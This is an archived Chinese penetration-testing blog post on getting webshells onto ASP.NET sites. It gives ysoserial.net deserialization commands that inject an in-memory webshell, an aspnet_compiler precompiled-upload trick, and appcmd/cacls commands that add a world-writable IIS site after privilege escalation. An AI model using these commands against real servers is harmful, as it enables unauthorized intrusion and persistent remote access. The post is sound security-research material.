---
title: asp.net无法getshell的一些解决办法 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/aspnet-getshell-tips
published_at: '2021-06-28'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- asp.net
summary: 实际环境中经常碰到asp.net的站，这些站点多采用asp.net mvc、asp.net core或者是预编译等等，而采用这些方案最恶心的点在于无法拿到webshell来进行下一步渗透。
license: 版权归原作者所有
content_hash: sha256:017c3e5c90e08b7611d3ce4602fc5408b21e48cb55f67aae2e344605163b3497
---

> **原文标题**：asp.net无法getshell的一些解决办法 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/aspnet-getshell-tips>
> **发布日期**：2021-06-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# asp.net无法getshell的一些解决办法

实际环境中经常碰到asp.net的站，这些站点多采用asp.net mvc、asp.net core或者是预编译等等，而采用这些方案最恶心的点在于无法拿到webshell来进行下一步渗透。

Y4er2021年6月28日3 分钟阅读

[#asp.net](/tags/asp.net/)

文章目录

[预编译加跨目录文件上传](#预编译加跨目录文件上传)[反序列化](#反序列化)[基于反序列化的命令执行](#基于反序列化的命令执行)

实际环境中经常碰到asp.net的站，这些站点多采用asp.net mvc、asp.net core或者是预编译等等，而采用这些方案最恶心的点在于无法拿到webshell来进行下一步渗透。

本文主要讲解在asp.net中拿到shell的几种实际案例。

## 预编译加跨目录文件上传

当碰到任意文件上传时，预编译的站点不会执行我们上传的aspx文件，如下图

![image.png](./images/01.webp)

预编译配置文件在PrecompiledApp.config，修改updatable为true就能动态编译aspx文件了。

![image.png](./images/02.webp)

但是修改这个值需要重启iis，鸡肋。

另一种方法是直接上传编译好的aspx文件

```powershell
C:\Windows\Microsoft.NET\Framework64\v2.0.50727\aspnet_compiler -v \ -p src target -fixednames
```

![image.png](./images/03.webp)

生成的文件除了`PrecompiledApp.config`全部拖入目标网站

![image.png](./images/04.webp)

要求肯定是必须能跨目录，同时文件名可控

## 反序列化

反序列化可以随便执行csharp代码，写文件、执行命令拿回显都行。ysoserial.net有一个GhostWebShell的代码，可以通过ActivitySurrogateSelectorFromFile gadget来注入内存马

<https://github.com/pwntester/ysoserial.net/blob/master/ExploitClass/GhostWebShell.cs>

命令如下

```powershell
.\ysoserial.exe -f binaryformatter -g ActivitySurrogateDisableTypeCheck -c 123 // 4.8以上需要先禁用类型检查
.\ysoserial.exe -f binaryformatter -g ActivitySurrogateSelectorFromFile -c "C:\GhostWebShell.cs;System.dll;System.Web.dll"
```

反序列化的代码

![image.png](./images/05.webp)

发送序列化数据

![image.png](./images/06.webp)

最后会在 <http://localhost:49718/fakepath31337/1.aspx> 生成shell

而此时还有一种情况，shell需要进行POST请求，而有的路由不能进行POST，所以有时候就算注册了内存shell，连不上能把你恶心死。

所以有了我最后写的这种方法。

## 基于反序列化的命令执行

最后这种方法建立在可以执行命令的基础上，并且**需要提权**，我实际环境是基于反序列化的命令执行，先反序列化写了一个badpotato提权到system，然后通过iis的appcmd命令添加一个网站，在另一个网站放我的shell。

AppCmd可以做的一些事情：

1. 创建和配置站点、应用程序、应用程序池和虚拟目录
2. 启动和停止站点，并回收应用程序池
3. 列出正在运行的工作进程，并检查当前正在执行的请求
4. 搜索、操作、导出和导入 IIS 和 ASP.NET 配置

先看几个简单的命令

![image.png](./images/07.webp)

apps是iis中的应用程序，sites是网站，apppool是应用程序池。

一个app可以有多个site，site通过apppool来进行处理运行。

我们可以添加一个网站，并且设置应用程序池为`.NET v2.0`来使其可以执行aspx脚本程序，最后再写入shell文件即可。命令如下

```powershell
C:\windows\sytstem32\inetsrv\APPCMD add site /name:test /bindings:"http/*:81:" /physicalPath:"C:\windows\temp\123"
cacls.exe C:\windows\temp\123 /e /t /g everyone:F
C:\windows\sytstem32\inetsrv\APPCMD set app "test/" /applicationPool:".NET v2.0"
```

![image.png](./images/08.webp)

此时在`C:\windows\temp\123`写shell就行了。

限制比较大：

1. appcmd要求高权限
2. 要求能执行命令
3. 其他的端口可以被访问到

这个东西可能不太实用，但是确实在一些不出网、需要正向代理或者需要webshell的时候非常有效。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**CVE-2021-22941 Citrix ShareFile Storage RCE**](/posts/citrix-sharefile-cve-2021-22941-rce/)

[下一篇 →**从svchost.exe转储RDP在线用户的明文密码**](/posts/dump-plaintext-credentials-from-termservice/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)
